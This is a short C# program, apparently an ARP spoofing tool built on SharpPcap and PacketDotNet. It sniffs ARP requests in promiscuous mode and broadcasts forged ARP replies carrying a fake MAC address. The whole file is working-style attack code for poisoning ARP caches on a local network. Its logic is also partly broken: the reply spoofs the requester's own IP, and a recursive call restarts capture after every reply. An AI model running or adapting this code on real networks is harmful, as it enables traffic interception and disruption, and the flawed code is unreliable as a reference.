using PacketDotNet;
using SharpPcap;
using System;
using System.Net;
using System.Net.NetworkInformation;


namespace ArpSpoofing
{
    internal class Program
    {
        
        static void Main(string[] args)
        {
            Spoof();
        }
        static void GetRequest(object sender, PacketCapture e)
        {
            var rawPacket = e.GetPacket();
            var packet = Packet.ParsePacket(rawPacket.LinkLayerType, rawPacket.Data);
            var arpPacket = packet.Extract<ArpPacket>();

            // 1. Ensure it's an ARP packet
            // 2. Filter for 'Request' (Who has) only
            if (arpPacket != null && arpPacket.Operation == ArpOperation.Request)
            {
                var requesterIp = arpPacket.SenderProtocolAddress;
                SendArpReply(requesterIp);

            }
        
        }
        static void Spoof()
        {
            var devices = CaptureDeviceList.Instance;
            var device = devices[5]; // choose which device to use 

            device.OnPacketArrival += new PacketArrivalEventHandler(GetRequest);
            device.Open(DeviceModes.Promiscuous, 1000);

            // 4. Set a filter so we only see ARP traffic
            device.Filter = "arp";

            device.StartCapture();
            Console.ReadLine();
            device.StopCapture();
        }
        static void SendArpReply(IPAddress ip)
        {
            var devices = CaptureDeviceList.Instance;
            var device = devices[5]; // choose correct NIC

            device.Open();

            var fakeMac = PhysicalAddress.Parse("AABBCCDDEEFF");
            var fakeIp = ip;

            var ethernet = new EthernetPacket(
                fakeMac,
                PhysicalAddress.Parse("FFFFFFFFFFFF"),
                EthernetType.Arp
            );

            var arp = new ArpPacket(
                ArpOperation.Response,
                fakeMac,
                fakeIp,
                PhysicalAddress.Parse("FFFFFFFFFFFF"),
                fakeIp
            );

            ethernet.PayloadPacket = arp;
            device.SendPacket(ethernet);
            Console.WriteLine($"Sent Reply to {ip}");
            device.Close();
            Spoof();
        }
        
    }
    
}
